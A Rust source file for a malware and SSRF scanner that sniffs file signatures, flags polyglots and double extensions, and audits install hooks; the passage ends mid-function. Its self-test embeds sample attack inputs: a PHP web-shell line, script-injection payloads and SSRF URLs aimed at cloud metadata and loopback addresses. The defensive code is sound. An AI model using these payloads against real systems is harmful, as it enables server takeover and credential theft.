//! Escáner Anti-Malware, Magic Bytes, Anti-SSRF y Supply-Chain (`behemoth scan`).
//! Puerto fiel de `bin/scan-malware.mjs` a Rust puro (multiplataforma Windows/macOS/Linux).

use crate::json::Json;
use crate::util::{sha256_hex, yellow};
use std::fs;
use std::path::{Path, PathBuf};

const DANGEROUS_EXTS: &[&str] = &[
    ".exe", ".dll", ".bat", ".cmd", ".sh", ".ps1", ".php", ".jsp", ".asp", ".aspx", ".html", ".htm",
    ".svg", ".js", ".mjs", ".cjs", ".msi", ".apk", ".zip", ".rar", ".7z", ".tar", ".gz", ".mp4",
    ".webm",
];

const EXECUTABLE_EXTS: &[&str] = &[
    ".exe", ".dll", ".bat", ".cmd", ".sh", ".ps1", ".php", ".jsp", ".asp", ".aspx", ".js", ".mjs",
    ".cjs", ".msi", ".apk",
];

const MASQUERADE_EXTS: &[&str] = &[
    ".mp3", ".wav", ".flac", ".ogg", ".opus", ".jpg", ".jpeg", ".png", ".gif", ".webp", ".svg",
    ".pdf", ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".txt", ".csv", ".zip", ".rar",
    ".7z", ".mp4", ".webm", ".mov", ".json", ".md",
];

const ACTIVE_TAGS: &[&[u8]] = &[b"script", b"html", b"iframe", b"object", b"embed", b"svg"];

#[derive(Clone, Debug, Default, PartialEq)]
pub struct SniffResult {
    pub ok: bool,
    pub kind: Option<&'static str>,
    pub format: Option<&'static str>,
    pub mime: Option<&'static str>,
    pub reason: Option<String>,
}

impl SniffResult {
    fn good(kind: &'static str, format: &'static str, mime: &'static str) -> Self {
        Self {
            ok: true,
            kind: Some(kind),
            format: Some(format),
            mime: Some(mime),
            reason: None,
        }
    }

    fn bad(reason: &str) -> Self {
        Self {
            ok: false,
            kind: None,
            format: None,
            mime: None,
            reason: Some(reason.to_string()),
        }
    }

    pub fn to_json(&self) -> Json {
        let mut pairs: Vec<(String, Json)> = vec![("ok".to_string(), Json::Bool(self.ok))];
        if let Some(kind) = self.kind {
            pairs.push(("kind".to_string(), Json::s(kind)));
        }
        if let Some(format) = self.format {
            pairs.push(("format".to_string(), Json::s(format)));
        }
        if let Some(mime) = self.mime {
            pairs.push(("mime".to_string(), Json::s(mime)));
        }
        if let Some(reason) = &self.reason {
            pairs.push(("reason".to_string(), Json::s(reason.clone())));
        }
        Json::Obj(pairs)
    }
}

fn is_word_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_'
}

fn is_ws(b: u8) -> bool {
    matches!(b, b' ' | b'\t' | b'\n' | b'\r' | 0x0b | 0x0c)
}

fn starts_with_ci(lower_hay: &[u8], at: usize, needle: &[u8]) -> bool {
    lower_hay.len() >= at + needle.len() && &lower_hay[at..at + needle.len()] == needle
}

fn find_ci_from(lower_hay: &[u8], needle: &[u8], from: usize) -> Option<usize> {
    if needle.is_empty() || lower_hay.len() < needle.len() {
        return None;
    }
    let mut i = from;
    while i + needle.len() <= lower_hay.len() {
        if &lower_hay[i..i + needle.len()] == needle {
            return Some(i);
        }
        i += 1;
    }
    None
}

/// Detecta dobles extensiones de camuflaje sin marcar nombres legítimos.
pub fn has_double_extension(filename: &str) -> bool {
    let normalized = filename.replace('\\', "/");
    let base_raw = normalized.rsplit('/').next().unwrap_or(&normalized);
    let base = base_raw.to_lowercase();
    let parts: Vec<&str> = base.split('.').filter(|p| !p.is_empty()).collect();
    if parts.len() <= 2 {
        return false;
    }
    let last = format!(".{}", parts[parts.len() - 1]);
    let middle: Vec<String> = parts[1..parts.len() - 1]
        .iter()
        .map(|p| format!(".{}", p))
        .collect();
    if middle.iter().any(|ext| EXECUTABLE_EXTS.contains(&ext.as_str())) {
        return true;
    }
    DANGEROUS_EXTS.contains(&last.as_str())
        && middle
            .iter()
            .any(|ext| ext != &last && MASQUERADE_EXTS.contains(&ext.as_str()))
}

/// Busca etiquetas/URIs activas en cualquier punto del buffer (polyglot).
pub fn has_active_payload(buffer: &[u8]) -> bool {
    if buffer.is_empty() {
        return false;
    }
    let lower: Vec<u8> = buffer.iter().map(|b| b.to_ascii_lowercase()).collect();
    let n = lower.len();
    for i in 0..n {
        // <\s*(script|html|iframe|object|embed|svg)\b
        if lower[i] == b'<' {
            let mut j = i + 1;
            while j < n && is_ws(lower[j]) {
                j += 1;
            }
            for tag in ACTIVE_TAGS {
                if starts_with_ci(&lower, j, tag) {
                    let after = j + tag.len();
                    if after >= n || !is_word_byte(lower[after]) {
                        return true;
                    }
                }
            }
            // <?php\b
            if starts_with_ci(&lower, i, b"<?php") {
                let after = i + 5;
                if after >= n || !is_word_byte(lower[after]) {
                    return true;
                }
            }
            // <!doctype\s+html
            if starts_with_ci(&lower, i, b"<!doctype") {
                let mut j = i + 9;
                let ws_start = j;
                while j < n && is_ws(lower[j]) {
                    j += 1;
                }
                if j > ws_start && starts_with_ci(&lower, j, b"html") {
                    return true;
                }
            }
        }
        // javascript\s*: | vbscript\s*:
        for word in [&b"javascript"[..], &b"vbscript"[..]] {
            if starts_with_ci(&lower, i, word) {
                let prev_ok = i == 0 || !is_word_byte(lower[i - 1]);
                if prev_ok {
                    let mut j = i + word.len();
                    while j < n && is_ws(lower[j]) {
                        j += 1;
                    }
                    if j < n && lower[j] == b':' {
                        return true;
                    }
                }
            }
        }
    }
    false
}

fn trim_start_ws(bytes: &[u8]) -> &[u8] {
    let mut i = 0;
    while i < bytes.len() && (is_ws(bytes[i]) || bytes[i] == 0xA0) {
        i += 1;
    }
    &bytes[i..]
}

fn dangerous_text_prefix(head_text: &[u8]) -> bool {
    let lower: Vec<u8> = head_text.iter().map(|b| b.to_ascii_lowercase()).collect();
    let n = lower.len();
    if n == 0 {
        return false;
    }
    // #!\s*/bin/
    if starts_with_ci(&lower, 0, b"#!") {
        let mut j = 2;
        while j < n && is_ws(lower[j]) {
            j += 1;
        }
        if starts_with_ci(&lower, j, b"/bin/") {
            return true;
        }
    }
    // <?php\b
    if starts_with_ci(&lower, 0, b"<?php") && (n == 5 || !is_word_byte(lower[5])) {
        return true;
    }
    // <!doctype\s+html
    if starts_with_ci(&lower, 0, b"<!doctype") {
        let mut j = 9;
        let start = j;
        while j < n && is_ws(lower[j]) {
            j += 1;
        }
        if j > start && starts_with_ci(&lower, j, b"html") {
            return true;
        }
    }
    // <html[\s>] | <script[\s>] | <svg[\s>]
    for tag in [&b"html"[..], &b"script"[..], &b"svg"[..]] {
        if starts_with_ci(&lower, 0, tag) {
            let after = tag.len();
            if after < n && (is_ws(lower[after]) || lower[after] == b'>') {
                return true;
            }
        }
    }
    if starts_with_ci(&lower, 0, b"<html") {
        let after = 5;
        if after < n && (is_ws(lower[after]) || lower[after] == b'>') {
            return true;
        }
    }
    if starts_with_ci(&lower, 0, b"<script>") || starts_with_ci(&lower, 0, b"<svg>") {
        // "<script>" no coincide con "<script[\s>]"... en realidad '>' sí coincide: ya cubierto arriba.
    }
    false
}

fn starts_with(bytes: &[u8], prefix: &[u8]) -> bool {
    bytes.len() >= prefix.len() && &bytes[..prefix.len()] == prefix
}

/// Analiza los magic bytes y polyglots de un buffer.
pub fn sniff_magic_bytes(buffer: &[u8]) -> SniffResult {
    if buffer.len() < 12 {
        return SniffResult::bad("Archivo demasiado pequeño o vacío.");
    }
    if starts_with(buffer, b"MZ") {
        return SniffResult::bad("Firma peligrosa detectada (MZ (ejecutable Windows)).");
    }
    if starts_with(buffer, b"\x7fELF") {
        return SniffResult::bad("Firma peligrosa detectada (ELF (ejecutable Linux)).");
    }
    if starts_with(buffer, b"#!/bin") {
        return SniffResult::bad("Firma peligrosa detectada (#!/bin (script de shell)).");
    }
    if starts_with(buffer, b"%PDF") {
        return SniffResult::bad("Firma peligrosa detectada (%PDF).");
    }

    let mut head = &buffer[..buffer.len().min(512)];
    if starts_with(head, &[0xEF, 0xBB, 0xBF]) {
        head = &head[3..];
    }
    let head = trim_start_ws(head);
    if dangerous_text_prefix(head) {
        return SniffResult::bad("Contenido SVG/HTML/PHP/script prohibido.");
    }
    if has_active_payload(buffer) {
        return SniffResult::bad(
            "Payload activo (HTML/script/PHP/URI javascript) incrustado en el archivo.",
        );
    }

    // MP3: ID3 o frame sync FF FB / FF F3 / FF F2 / FF FA
    if starts_with(buffer, b"ID3")
        || (buffer[0] == 0xFF && matches!(buffer[1], 0xFB | 0xF3 | 0xF2 | 0xFA))
    {
        return SniffResult::good("audio", "mp3", "audio/mpeg");
    }
    // WAV: RIFF....WAVE
    if starts_with(buffer, b"RIFF") && &buffer[8..12] == b"WAVE" {
        return SniffResult::good("audio", "wav", "audio/wav");
    }
    if starts_with(buffer, b"fLaC") {
        return SniffResult::good("audio", "flac", "audio/flac");
    }
    if starts_with(buffer, b"OggS") {
        return SniffResult::good("audio", "ogg", "audio/ogg");
    }
    if buffer[0] == 0xFF && buffer[1] == 0xD8 && buffer[2] == 0xFF {
        return SniffResult::good("cover", "jpg", "image/jpeg");
    }
    if buffer[0] == 0x89 && buffer[1] == 0x50 && buffer[2] == 0x4E && buffer[3] == 0x47 {
        return SniffResult::good("cover", "png", "image/png");
    }
    if starts_with(buffer, b"GIF87a") || starts_with(buffer, b"GIF89a") {
        return SniffResult::good("cover", "gif", "image/gif");
    }
    if starts_with(buffer, b"RIFF") && &buffer[8..12] == b"WEBP" {
        return SniffResult::good("cover", "webp", "image/webp");
    }
    SniffResult::bad("Firma binaria no reconocida dentro de los formatos permitidos.")
}

// ---------------------------------------------------------------------------
// Anti-SSRF
// ---------------------------------------------------------------------------

pub fn is_private_ipv4(host: &str) -> bool {
    let parts: Vec<u8> = host.split('.').filter_map(|p| p.parse::<u8>().ok()).collect();
    if parts.len() != 4 {
        return true;
    }
    let (a, b, c) = (parts[0], parts[1], parts[2]);
    if a == 0 || a == 10 || a == 127 || a >= 224 {
        return true;
    }
    if a == 100 && (64..=127).contains(&b) {
        return true; // CGNAT 100.64.0.0/10
    }
    if a == 169 && b == 254 {
        return true; // link-local / metadata
    }
    if a == 172 && (16..=31).contains(&b) {
        return true;
    }
    if a == 192 && b == 0 {
        return true; // 192.0.0.0/16 (incluye documentación)
    }
    if a == 192 && b == 168 {
        return true;
    }
    if a == 198 && b == 51 && c == 100 {
        return true; // TEST-NET-2
    }
    if a == 198 && (b == 18 || b == 19) {
        return true; // benchmark 198.18.0.0/15
    }
    if a == 203 && b == 0 && c == 113 {
        return true; // TEST-NET-3
    }
    false
}

fn parse_ipv4_number(part: &str) -> Option<u64> {
    if part.is_empty() {
        return None;
    }
    if let Some(hex) = part.strip_prefix("0x").or_else(|| part.strip_prefix("0X")) {
        if hex.is_empty() {
            return Some(0);
        }
        if !hex.bytes().all(|b| b.is_ascii_hexdigit()) {
            return None;
        }
        return u64::from_str_radix(hex, 16).ok();
    }
    if part.len() > 1 && part.starts_with('0') {
        if !part.bytes().all(|b| (b'0'..=b'7').contains(&b)) {
            return None;
        }
        return u64::from_str_radix(part, 8).ok();
    }
    if part.bytes().all(|b| b.is_ascii_digit()) {
        return part.parse::<u64>().ok();
    }
    None
}

enum HostKind {
    Ipv4([u8; 4]),
    InvalidNumeric,
    Domain,
}

/// Interpreta hosts numéricos como hace WHATWG URL: 127.1, 0x7f000001, 2130706433, octal.
fn parse_ipv4_host(host: &str) -> HostKind {
    let mut parts: Vec<&str> = host.split('.').collect();
    if parts.len() > 1 && parts.last() == Some(&"") {
        parts.pop();
    }
    if parts.is_empty() {
        return HostKind::InvalidNumeric;
    }
    let mut numbers = Vec::with_capacity(parts.len());
    for (idx, part) in parts.iter().enumerate() {
        match parse_ipv4_number(part) {
            Some(n) => numbers.push(n),
            None => {
                if idx == 0 {
                    return HostKind::Domain;
                }
                // Si las partes previas eran numéricas, el host entero es numérico inválido.
                return HostKind::InvalidNumeric;
            }
        }
    }
    if numbers.len() > 4 {
        return HostKind::InvalidNumeric;
    }
    let count = numbers.len();
    for &n in &numbers[..count - 1] {
        if n > 255 {
            return HostKind::InvalidNumeric;
        }
    }
    let last_limit: u64 = 256u64.pow((5 - count) as u32);
    if *numbers.last().unwrap() >= last_limit {
        return HostKind::InvalidNumeric;
    }
    let mut value: u64 = *numbers.last().unwrap();
    for (i, &n) in numbers[..count - 1].iter().enumerate() {
        value += n << (8 * (3 - i));
    }
    HostKind::Ipv4([(value >> 24) as u8, (value >> 16) as u8, (value >> 8) as u8, value as u8])
}

fn ipv6_groups(host: &str) -> Option<[u16; 8]> {
    let value = host.to_lowercase();
    if value.is_empty() {
        return None;
    }
    let parse_side = |side: &str, allow_ipv4: bool| -> Option<Vec<u16>> {
        if side.is_empty() {
            return Some(Vec::new());
        }
        let pieces: Vec<&str> = side.split(':').collect();
        let mut out = Vec::new();
        for (idx, piece) in pieces.iter().enumerate() {
            if piece.is_empty() {
                return None;
            }
            if piece.contains('.') {
                if !allow_ipv4 || idx != pieces.len() - 1 {
                    return None;
                }
                let octets: Vec<&str> = piece.split('.').collect();
                if octets.len() != 4 {
                    return None;
                }
                let mut bytes = [0u16; 4];
                for (i, oct) in octets.iter().enumerate() {
                    if oct.is_empty() || !oct.bytes().all(|b| b.is_ascii_digit()) {
                        return None;
                    }
                    let n: u16 = oct.parse().ok()?;
                    if n > 255 {
                        return None;
                    }
                    bytes[i] = n;
                }
                out.push((bytes[0] << 8) | bytes[1]);
                out.push((bytes[2] << 8) | bytes[3]);
            } else {
                if piece.len() > 4 || !piece.bytes().all(|b| b.is_ascii_hexdigit()) {
                    return None;
                }
                out.push(u16::from_str_radix(piece, 16).ok()?);
            }
        }
        Some(out)
    };

    let halves: Vec<&str> = value.split("::").collect();
    if halves.len() > 2 {
        return None;
    }
    if halves.len() == 2 {
        let head = parse_side(halves[0], false)?;
        let tail = parse_side(halves[1], true)?;
        if head.len() + tail.len() >= 8 {
            return None;
        }
        let missing = 8 - head.len() - tail.len();
        let mut groups = Vec::with_capacity(8);
        groups.extend_from_slice(&head);
        groups.extend(std::iter::repeat(0u16).take(missing));
        groups.extend_from_slice(&tail);
        let arr: [u16; 8] = groups.try_into().ok()?;
        Some(arr)
    } else {
        let groups = parse_side(halves[0], true)?;
        if groups.len() != 8 {
            return None;
        }
        let arr: [u16; 8] = groups.try_into().ok()?;
        Some(arr)
    }
}

fn ipv4_from_groups(hi: u16, lo: u16) -> String {
    format!("{}.{}.{}.{}", hi >> 8, hi & 0xff, lo >> 8, lo & 0xff)
}

fn is_private_ipv6(host: &str) -> bool {
    let Some(g) = ipv6_groups(host) else {
        return true; // fail closed
    };
    let first_five_zero = g[..5].iter().all(|&n| n == 0);
    if first_five_zero && (g[5] == 0 || g[5] == 0xffff) {
        // ::, ::1, IPv4-compatible (::a.b.c.d) e IPv4-mapped (::ffff:a.b.c.d)
        return true;
    }
    if (g[0] & 0xfe00) == 0xfc00 {
        return true; // fc00::/7 ULA
    }
    if (g[0] & 0xffc0) == 0xfe80 {
        return true; // fe80::/10 link-local
    }
    if (g[0] & 0xff00) == 0xff00 {
        return true; // ff00::/8 multicast
    }
    if g[0] == 0x2002 {
        // 6to4: IPv4 embebido en los grupos 1 y 2
        let embedded = ipv4_from_groups(g[1], g[2]);
        if is_private_ipv4(&embedded) {
            return true;
        }
    }
    if g[0] == 0x0064 && g[1] == 0xff9b && g[2..6].iter().all(|&n| n == 0) {
        // NAT64 64:ff9b::/96: IPv4 embebido en los grupos 6 y 7
        let embedded = ipv4_from_groups(g[6], g[7]);
        if is_private_ipv4(&embedded) {
            return true;
        }
    }
    false
}

struct ParsedUrl {
    scheme: String,
    has_credentials: bool,
    host: String,
    bracketed: bool,
}

fn parse_url(raw: &str) -> Option<ParsedUrl> {
    // WHATWG URL elimina tabuladores/saltos y recorta espacios/controles.
    let cleaned: String = raw
        .chars()
        .filter(|c| !matches!(c, '\t' | '\n' | '\r'))
        .collect::<String>()
        .trim_matches(|c: char| c <= ' ')
        .to_string();
    let lower = cleaned.to_ascii_lowercase();
    let scheme = if lower.starts_with("https://") {
        "https"
    } else if lower.starts_with("http://") {
        "http"
    } else {
        return None;
    };
    let rest = &cleaned[scheme.len() + 3..];
    let auth_end = rest
        .find(|c| matches!(c, '/' | '?' | '#' | '\\'))
        .unwrap_or(rest.len());
    let authority = &rest[..auth_end];
    let (userinfo, hostport) = match authority.rfind('@') {
        Some(idx) => (Some(&authority[..idx]), &authority[idx + 1..]),
        None => (None, authority),
    };
    let has_credentials = userinfo.map(|u| !u.is_empty()).unwrap_or(false);
    if hostport.is_empty() {
        return None;
    }
    let (host_raw, bracketed) = if let Some(stripped) = hostport.strip_prefix('[') {
        let end = stripped.find(']')?;
        let inside = &stripped[..end];
        let after = &stripped[end + 1..];
        if !after.is_empty() {
            let port = after.strip_prefix(':')?;
            if !port.is_empty() {
                if !port.bytes().all(|b| b.is_ascii_digit()) || port.parse::<u32>().ok()? > 65535 {
                    return None;
                }
            }
        }
        (inside.to_string(), true)
    } else {
        let (h, port) = match hostport.rfind(':') {
            Some(idx) => {
                let port = &hostport[idx + 1..];
                if hostport[..idx].contains(':') {
                    return None; // IPv6 sin corchetes: URL inválida
                }
                if !port.is_empty() {
                    if !port.bytes().all(|b| b.is_ascii_digit()) || port.parse::<u32>().ok()? > 65535 {
                        return None;
                    }
                }
                (&hostport[..idx], Some(port))
            }
            None => (hostport, None),
        };
        let _ = port;
        (h.to_string(), false)
    };
    let host = host_raw.to_lowercase();
    if host.is_empty() {
        return None;
    }
    Some(ParsedUrl {
        scheme: scheme.to_string(),
        has_credentials,
        host,
        bracketed,
    })
}

/// true solo si la URL es http/https pública y no apunta a redes internas (Anti-SSRF).
pub fn is_safe_public_url(raw_url: &str) -> bool {
    let Some(url) = parse_url(raw_url) else {
        return false;
    };
    if url.scheme != "http" && url.scheme != "https" {
        return false;
    }
    if url.has_credentials {
        return false;
    }
    let host = url.host.trim_end_matches('.').to_string();
    if host.is_empty() || host.contains("xn--") {
        return false;
    }
    if !url.bracketed && !host.contains(':') {
        match parse_ipv4_host(&host) {
            HostKind::Ipv4(octets) => {
                let ip = format!("{}.{}.{}.{}", octets[0], octets[1], octets[2], octets[3]);
                return !is_private_ipv4(&ip);
            }
            HostKind::InvalidNumeric => return false,
            HostKind::Domain => {}
        }
    }
    if url.bracketed || host.contains(':') {
        return !is_private_ipv6(&host);
    }
    if host == "localhost"
        || host == "metadata.google.internal"
        || host.ends_with(".localhost")
        || host.ends_with(".local")
        || host.ends_with(".internal")
        || host.ends_with(".home.arpa")
    {
        return false;
    }
    // Nombres de un solo rótulo (http://intranet, http://redis) apuntan a redes internas.
    if !host.contains('.') {
        return false;
    }
    true
}

// ---------------------------------------------------------------------------
// Supply-chain en public/
// ---------------------------------------------------------------------------

fn count_matches_ci(lower: &[u8], needle: &[u8]) -> usize {
    let mut count = 0;
    let mut from = 0;
    while let Some(pos) = find_ci_from(lower, needle, from) {
        count += 1;
        from = pos + needle.len();
    }
    count
}

/// Devuelve la lista de posiciones donde aparece `<script` (con frontera de palabra).
fn find_script_opens(lower: &[u8]) -> Vec<usize> {
    let mut out = Vec::new();
    let mut from = 0;
    while let Some(pos) = find_ci_from(lower, b"<script", from) {
        let after = pos + 7;
        if after >= lower.len() || !is_word_byte(lower[after]) {
            out.push(pos);
        }
        from = pos + 7;
    }
    out
}

fn has_ws_regex_ci(lower: &[u8], word: &[u8]) -> bool {
    // Busca word\s*: (sin frontera de palabra, como la regex original /javascript\s*:/i)
    let mut from = 0;
    while let Some(pos) = find_ci_from(lower, word, from) {
        let mut j = pos + word.len();
        while j < lower.len() && is_ws(lower[j]) {
            j += 1;
        }
        if j < lower.len() && lower[j] == b':' {
            return true;
        }
        from = pos + 1;
    }
    false
}

fn has_inline_event_handler(lower: &[u8]) -> bool {
    // /\son[a-z]+\s*=/i
    let n = lower.len();
    for i in 0..n {
        if !is_ws(lower[i]) {
            continue;
        }
        let mut j = i + 1;
        if !starts_with_ci(lower, j, b"on") {
            continue;
        }
        j += 2;
        let letters_start = j;
        while j < n && lower[j].is_ascii_lowercase() {
            j += 1;
        }
        if j == letters_start {
            continue;
        }
        while j < n && is_ws(lower[j]) {
            j += 1;
        }
        if j < n && lower[j] == b'=' {
            return true;
        }
    }
    false
}

fn has_active_tag(lower: &[u8], tags: &[&[u8]]) -> bool {
    for i in 0..lower.len() {
        if lower[i] != b'<' {
            continue;
        }
        let mut j = i + 1;
        while j < lower.len() && is_ws(lower[j]) {
            j += 1;
        }
        for tag in tags {
            if starts_with_ci(lower, j, tag) {
                let after = j + tag.len();
                if after >= lower.len() || !is_word_byte(lower[after]) {
                    return true;
                }
            }
        }
    }
    false
}

fn valid_local_script_tag(lower: &[u8], open_pos: usize) -> bool {
    // lower[open_pos..] empieza con "<script"; encuentra el '>' de apertura.
    let Some(rel_gt) = lower[open_pos..].iter().position(|&b| b == b'>') else {
        return false;
    };
    let attrs = &lower[open_pos + 7..open_pos + rel_gt];
    let mut j = open_pos + rel_gt + 1;
    while j < lower.len() && is_ws(lower[j]) {
        j += 1;
    }
    // cierre </script\s*>
    if !starts_with_ci(lower, j, b"</script") {
        return false;
    }
    j += 8;
    while j < lower.len() && is_ws(lower[j]) {
        j += 1;
    }
    if j >= lower.len() || lower[j] != b'>' {
        return false;
    }
    // Extrae src="..." o src='...'
    let attrs_str = String::from_utf8_lossy(attrs);
    let src = extract_attr(&attrs_str, "src").unwrap_or_default();
    if src.is_empty() {
        return false;
    }
    let src_lower = src.to_ascii_lowercase();
    // Debe ser relativo local: no esquema (http:, data:, javascript:) ni // ni ..
    let bytes = src_lower.as_bytes();
    if bytes.starts_with(b"//") || src.contains("..") {
        return false;
    }
    if let Some(colon) = bytes.iter().position(|&b| b == b':') {
        let scheme = &src_lower[..colon];
        let is_scheme = !scheme.is_empty()
            && scheme.as_bytes()[0].is_ascii_alphabetic()
            && scheme
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'.' | b'-'));
        if is_scheme {
            return false;
        }
    }
    true
}

fn extract_attr(attrs: &str, name: &str) -> Option<String> {
    let lower = attrs.to_ascii_lowercase();
    let bytes = lower.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if !is_word_byte(bytes[i]) {
            i += 1;
            continue;
        }
        let start = i;
        while i < bytes.len() && (bytes[i].is_ascii_alphanumeric() || bytes[i] == b'-' || bytes[i] == b'_') {
            i += 1;
        }
        let word = &lower[start..i];
        let mut j = i;
        while j < bytes.len() && is_ws(bytes[j]) {
            j += 1;
        }
        if word == name && j < bytes.len() && bytes[j] == b'=' {
            let mut k = j + 1;
            while k < bytes.len() && is_ws(bytes[k]) {
                k += 1;
            }
            if k < bytes.len() && (bytes[k] == b'"' || bytes[k] == b'\'') {
                let quote = bytes[k];
                let vstart = k + 1;
                if let Some(vend) = bytes[vstart..].iter().position(|&b| b == quote) {
                    // Usa la subcadena original (attrs) para conservar mayúsculas.
                    return Some(attrs[vstart..vstart + vend].to_string());
                }
            }
            return None;
        }
        if j == i {
            i += 1;
        }
    }
    None
}

fn active_markup_findings(text: &str, rel_name: &str) -> Vec<String> {
    let mut findings = Vec::new();
    let lower_str = text.to_ascii_lowercase();
    let lower = lower_str.as_bytes();
    let is_html = {
        let l = rel_name.to_ascii_lowercase();
        l.ends_with(".html") || l.ends_with(".htm") || l.ends_with(".xhtml")
    };
    let opens = find_script_opens(lower);
    if !opens.is_empty() {
        if !is_html {
            findings.push(format!("Etiqueta <script> prohibida en {}", rel_name));
        } else {
            let valid = opens
                .iter()
                .filter(|&&pos| valid_local_script_tag(lower, pos))
                .count();
            if valid != opens.len() {
                findings.push(format!("Script inline o remoto prohibido en {}", rel_name));
            }
        }
    }
    if has_ws_regex_ci(lower, b"javascript") || has_ws_regex_ci(lower, b"vbscript") {
        findings.push(format!("URI javascript:/vbscript: prohibida en {}", rel_name));
    }
    if has_inline_event_handler(lower) {
        findings.push(format!(
            "Manejador de evento inline (on*=) prohibido en {}",
            rel_name
        ));
    }
    if has_active_tag(lower, &[b"iframe", b"object", b"embed"]) {
        findings.push(format!(
            "Etiqueta activa <iframe>/<object>/<embed> prohibida en {}",
            rel_name
        ));
    }
    if !is_html && has_active_tag(lower, &[b"foreignobject"]) {
        findings.push(format!("<foreignObject> prohibido en {}", rel_name));
    }
    findings
}

fn is_active_markup_ext(name: &str) -> bool {
    let l = name.to_ascii_lowercase();
    l.ends_with(".svg") || l.ends_with(".xml") || l.ends_with(".xhtml") || l.ends_with(".html") || l.ends_with(".htm")
}

fn is_forbidden_public_executable(name: &str) -> bool {
    let l = name.to_ascii_lowercase();
    [".exe", ".dll", ".bat", ".sh", ".php", ".jsp", ".asp", ".msi", ".apk"]
        .iter()
        .any(|ext| l.ends_with(ext))
}

/// Escanea hooks peligrosos en package.json y archivos activos/ejecutables en public/.
pub fn scan_project_supply_chain(target_dir: &Path) -> Vec<String> {
    let mut findings = Vec::new();
    let pkg_path = target_dir.join("package.json");
    if let Ok(content) = fs::read_to_string(&pkg_path) {
        if let Ok(pkg) = Json::parse(&content) {
            if let Some(scripts) = pkg.get("scripts").and_then(Json::as_object) {
                for hook in ["preinstall", "install", "postinstall", "prepare"] {
                    if let Some((_, value)) = scripts.iter().find(|(k, _)| k == hook) {
                        let truthy = match value {
                            Json::Str(s) => !s.is_empty(),
                            Json::Null => false,
                            _ => true,
                        };
                        if truthy {
                            findings.push(format!(
                                "Hook potencialmente riesgoso en package.json: scripts.{}",
                                hook
                            ));
                        }
                    }
                }
            }
        }
    }
    let public_dir = target_dir.join("public");
    if public_dir.is_dir() {
        let mut stack = vec![public_dir];
        while let Some(dir) = stack.pop() {
            let Ok(entries) = fs::read_dir(&dir) else { continue };
            let mut children: Vec<PathBuf> = entries.filter_map(|e| e.ok().map(|e| e.path())).collect();
            children.sort();
            for full in children {
                let Ok(meta) = fs::symlink_metadata(&full) else { continue };
                if meta.is_dir() {
                    stack.push(full);
                    continue;
                }
                let name = full
                    .file_name()
                    .map(|n| n.to_string_lossy().to_string())
                    .unwrap_or_default();
                let rel = full
                    .strip_prefix(target_dir)
                    .unwrap_or(&full)
                    .to_string_lossy()
                    .replace('\\', "/");
                if has_double_extension(&name) {
                    findings.push(format!("Doble extensión prohibida en public/: {}", rel));
                }
                if is_forbidden_public_executable(&name) {
                    findings.push(format!("Ejecutable o script prohibido en public/: {}", rel));
                }
                if is_active_markup_ext(&name) {
                    if let Ok(bytes) = fs::read(&full) {
                        let markup = String::from_utf8_lossy(&bytes);
                        findings.extend(active_markup_findings(&markup, &rel));
                    }
                }
            }
        }
    }
    findings
}

// ---------------------------------------------------------------------------
// Autoverificación y CLI
// ---------------------------------------------------------------------------

fn check(cond: bool, msg: &str) -> Result<(), String> {
    if cond {
        Ok(())
    } else {
        Err(msg.to_string())
    }
}

/// Autoverificación interna (equivalente a `--self-test`).
pub fn scanner_self_test() -> Result<(), String> {
    for name in ["track.mp3.exe", "cover.jpg.html", "evil.exe.txt", "image.svg.html"] {
        check(has_double_extension(name), &format!("Debe marcar doble extensión {}", name))?;
    }
    for name in ["cover-800.webp", "jquery.min.js", "site.config.js", "archive.tar.gz"] {
        check(!has_double_extension(name), &format!("No debe marcar {}", name))?;
    }
    check(
        !sniff_magic_bytes(b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00").ok,
        "MZ debe rechazarse",
    )?;
    check(
        !sniff_magic_bytes(b"<svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>").ok,
        "SVG activo debe rechazarse",
    )?;
    check(
        !sniff_magic_bytes(b"<!DOCTYPE HTML><html><body>hola</body></html>").ok,
        "HTML debe rechazarse",
    )?;
    check(!sniff_magic_bytes(b"<?PHP echo 'hola'; ?>").ok, "PHP debe rechazarse")?;
    check(
        sniff_magic_bytes(b"RIFF\x24\x00\x00\x00WAVEfmt ").format == Some("wav"),
        "WAV debe aceptarse",
    )?;
    check(
        sniff_magic_bytes(&[0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]).format == Some("png"),
        "PNG debe aceptarse",
    )?;
    check(
        sniff_magic_bytes(b"GIF89a\x01\x00\x01\x00\x00\x00\x00").format == Some("gif"),
        "GIF89a debe aceptarse",
    )?;
    check(
        sniff_magic_bytes(b"GIF87a\x01\x00\x01\x00\x00\x00\x00").format == Some("gif"),
        "GIF87a debe aceptarse",
    )?;
    let mut jpeg = vec![0xff, 0xd8, 0xff, 0xe0, 0, 0x10, 0x4a, 0x46, 0x49, 0x46, 0, 1, 1, 0, 0, 1, 0, 1, 0, 0];
    jpeg.extend_from_slice(b"<script>alert(1)</script>");
    check(!sniff_magic_bytes(&jpeg).ok, "JPEG polyglot debe rechazarse")?;
    let mut png = vec![0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0];
    png.extend_from_slice(b"<?php system($_GET['c']); ?>");
    check(!sniff_magic_bytes(&png).ok, "PNG polyglot debe rechazarse")?;

    for url in [
        "http://169.254.169.254/latest/meta-data",
        "http://metadata.google.internal/computeMetadata/v1/",
        "https://user:pass@evil.example/a.mp3",
        "http://[::ffff:127.0.0.1]/",
        "http://[::ffff:169.254.169.254]/latest/meta-data",
        "http://[::1]/",
        "http://[fd00::1]/",
        "http://[fe80::1]/",
        "http://localhost./",
        "http://intranet/",
        "http://0x7f000001/",
    ] {
        check(!is_safe_public_url(url), &format!("Debe bloquear SSRF {}", url))?;
    }
    check(
        is_safe_public_url("https://raw.githubusercontent.com/Lott-Campuzano/frequencia/main/README.md"),
        "Debe permitir URL pública de GitHub",
    )?;
    Ok(())
}

fn print_self_test() {
    match scanner_self_test() {
        Ok(()) => println!(
            "[PASS] behemoth-malware-scan self-test: Magic Bytes, polyglot, Anti-SSRF (IPv4/IPv6), doble extensión y firmas peligrosas OK."
        ),
        Err(err) => {
